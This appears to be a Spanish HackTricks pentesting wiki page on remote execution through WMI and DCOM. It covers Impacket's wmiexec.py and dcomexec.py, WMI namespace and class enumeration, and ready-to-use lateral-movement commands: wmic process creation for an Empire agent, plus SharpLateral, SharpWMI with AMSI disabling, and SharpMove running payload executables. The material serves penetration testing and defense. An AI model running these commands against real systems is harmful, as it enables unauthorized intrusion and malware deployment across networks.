# WmiExec

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-it-works-explained"></span>Cómo funciona: explicación

Se pueden abrir procesos en hosts cuando se conocen el nombre de usuario y la contraseña o el hash, mediante WMI. Wmiexec ejecuta comandos mediante WMI y ofrece una experiencia de shell semiinteractiva.

**dcomexec.py:** Este script utiliza distintos puntos de conexión DCOM para ofrecer una shell semiinteractiva similar a `wmiexec.py`. El valor seleccionado de `-object` elige el punto de conexión; entre los objetos compatibles se incluyen `MMC20.Application`, `ShellWindows` y `ShellBrowserWindow`, y este último proporciona la técnica de Shell Browser Window destacada en el tutorial original.<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="impacket-wmi-output-retrieval"></span>Recuperación de la salida de WMI de Impacket

`wmiexec.py` llama a `Win32_Process.Create` a través de DCOM/WMI con la cuenta de administrador proporcionada. De forma predeterminada, redirige stdout y stderr a un archivo temporal cuyo nombre empieza por `__` seguido de una marca de tiempo, en el recurso compartido `ADMIN$` del equipo de destino; lo lee a través de SMB y luego lo elimina. Por lo tanto, recuperar la salida requiere acceso DCOM, además de un recurso compartido en el que el proceso remoto pueda escribir y que se pueda leer a través de SMB. La opción `-share` selecciona otro recurso compartido para la salida; `-nooutput` ejecuta el comando sin crear una conexión SMB ni recuperar la salida.<sup>[[4]](#references)</sup>

Por tanto, un archivo `__` detectado en `ADMIN$` podría ser un artefacto temporal del resultado de un comando, y no un ejecutable preparado.<sup>[[4]](#references)[[5]](#references)</sup> El caso descrito también utilizó [valores del Registro de Windows para preparar y recuperar datos](../../generic-hacking/exfiltration.md#windows-registry-values-for-staging-and-return) de comandos ejecutados mediante DCOM/CIM; ese no es el método SMB predeterminado de `wmiexec.py` para obtener la salida.<sup>[[5]](#references)</sup>

```bash
wmiexec.py 'DOMAIN/USER:PASSWORD@target' 'whoami'
wmiexec.py -nooutput 'DOMAIN/USER:PASSWORD@target' 'whoami'
```

## <span class="translation-source-anchor" id="wmi-fundamentals"></span>Fundamentos de WMI

### <span class="translation-source-anchor" id="namespace"></span>Espacio de nombres

Organizado en una jerarquía de estilo directorio, el contenedor de nivel superior de WMI es \root, bajo el cual se organizan directorios adicionales, denominados espacios de nombres.<sup>[[1]](#references)</sup>
Comandos para enumerar los espacios de nombres:

```bash
# Retrieval of Root namespaces
gwmi -namespace "root" -Class "__Namespace" | Select Name

# Enumeration of all namespaces (administrator privileges may be required)
Get-WmiObject -Class "__Namespace" -Namespace "Root" -List -Recurse 2> $null | select __Namespace | sort __Namespace

# Listing of namespaces within "root\cimv2"
Get-WmiObject -Class "__Namespace" -Namespace "root\cimv2" -List -Recurse 2> $null | select __Namespace | sort __Namespace
```

Los comandos para enumerar las clases de un espacio de nombres son:

```bash
gwmwi -List -Recurse # Defaults to "root\cimv2" if no namespace specified
gwmi -Namespace "root/microsoft" -List -Recurse
```

### <span class="translation-source-anchor" id="classes"></span>**Clases**

Conocer el nombre de una clase de WMI, como win32_process, y el espacio de nombres en el que se encuentra es esencial para cualquier operación de WMI.
Comandos para enumerar las clases que empiezan por `win32`:

```bash
Get-WmiObject -Recurse -List -class win32* | more # Defaults to "root\cimv2"
gwmi -Namespace "root/microsoft" -List -Recurse -Class "MSFT_MpComput*"
```

Invocación de una clase:

```bash
# Defaults to "root/cimv2" when namespace isn't specified
Get-WmiObject -Class win32_share
Get-WmiObject -Namespace "root/microsoft/windows/defender" -Class MSFT_MpComputerStatus
```

### <span class="translation-source-anchor" id="methods"></span>Métodos

Se pueden ejecutar métodos, que son una o varias funciones ejecutables de las clases de WMI.

```bash
# Class loading, method listing, and execution
$c = [wmiclass]"win32_share"
$c.methods
# To create a share: $c.Create("c:\share\path","name",0,$null,"My Description")
```

```bash
# Method listing and invocation
Invoke-WmiMethod -Class win32_share -Name Create -ArgumentList @($null, "Description", $null, "Name", $null, "c:\share\path",0)
```

## <span class="translation-source-anchor" id="wmi-enumeration"></span>Enumeración de WMI

### <span class="translation-source-anchor" id="wmi-service-status"></span>Estado del servicio WMI

Comandos para verificar si el servicio WMI está operativo:

```bash
# WMI service status check
Get-Service Winmgmt

# Via CMD
net start | findstr "Instrumentation"
```

### <span class="translation-source-anchor" id="system-and-process-information"></span>Información del sistema y los procesos

Recopilación de información del sistema y los procesos mediante WMI:

```bash
Get-WmiObject -ClassName win32_operatingsystem | select * | more
Get-WmiObject win32_process | Select Name, Processid
```

Para los atacantes, WMI es una herramienta eficaz para enumerar datos confidenciales sobre sistemas o dominios.<sup>[[1]](#references)</sup>

```bash
wmic computerystem list full /format:list
wmic process list /format:list
wmic ntdomain list /format:list
wmic useraccount list /format:list
wmic group list /format:list
wmic sysaccount list /format:list
```

Es posible consultar WMI de forma remota para obtener información específica, como los administradores locales o los usuarios que han iniciado sesión, si se construyen los comandos con cuidado.

### <span class="translation-source-anchor" id="manual-remote-wmi-querying"></span>**Consultas manuales remotas de WMI**

Es posible identificar de forma sigilosa a los administradores locales de una máquina remota y a los usuarios que han iniciado sesión mediante consultas WMI específicas. `wmic` también permite leer un archivo de texto para ejecutar comandos simultáneamente en varios nodos.<sup>[[1]](#references)</sup>

Para ejecutar un proceso de forma remota mediante WMI, como implementar un agente de Empire, se utiliza la siguiente estructura de comando. La ejecución correcta se indica con un valor de retorno de «0»:<sup>[[1]](#references)</sup>

```bash
wmic /node:hostname /user:user path win32_process call create "empire launcher string here"
```

Este proceso ilustra la capacidad de WMI para la ejecución remota y la enumeración de sistemas, y destaca su utilidad tanto para la administración de sistemas como para las pruebas de penetración.

## <span class="translation-source-anchor" id="automatic-tools"></span>Herramientas automáticas

- [**SharpLateral**](https://github.com/mertdas/SharpLateral):

```bash
SharpLateral redwmi HOSTNAME C:\\Users\\Administrator\\Desktop\\malware.exe
```

- [**SharpWMI**](https://github.com/GhostPack/SharpWMI)

```bash
SharpWMI.exe action=exec [computername=HOST[,HOST2,...]] command=""C:\\temp\\process.exe [args]"" [amsi=disable] [result=true]
# Stealthier execution with VBS
SharpWMI.exe action=executevbs [computername=HOST[,HOST2,...]] [script-specification] [eventname=blah] [amsi=disable] [time-specs]
```

- [**https://github.com/0xthirteen/SharpMove**](https://github.com/0xthirteen/SharpMove):

```bash
SharpMove.exe action=query computername=remote.host.local query="select * from win32_process" username=domain\user password=password
SharpMove.exe action=create computername=remote.host.local command="C:\windows\temp\payload.exe" amsi=true username=domain\user password=password
SharpMove.exe action=executevbs computername=remote.host.local eventname=Debug amsi=true username=domain\\user password=password
```

- También puedes usar **`wmiexec` de Impacket**.


## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Uso de credenciales para tomar el control de equipos Windows: parte 3 (WMI y WinRM)](https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-3-wmi-and-winrm/)
- [2] [Fortra Impacket: dcomexec.py](https://github.com/fortra/impacket/blob/master/examples/dcomexec.py)
- [3] [Guía para principiantes del kit de herramientas Impacket, parte 1 – Hacking Articles (Internet Archive)](https://web.archive.org/web/20190822180831/https://www.hackingarticles.in/beginners-guide-to-impacket-tool-kit-part-1/)
- [4] [Fortra Impacket: wmiexec.py](https://github.com/fortra/impacket/blob/master/examples/wmiexec.py)
- [5] [Bitdefender: 3AM ataca escuelas europeas](https://www.bitdefender.com/en-us/blog/businessinsights/3am-ransomware-hybrid-ai-attack)


{{#include ../../banners/hacktricks-training.md}}
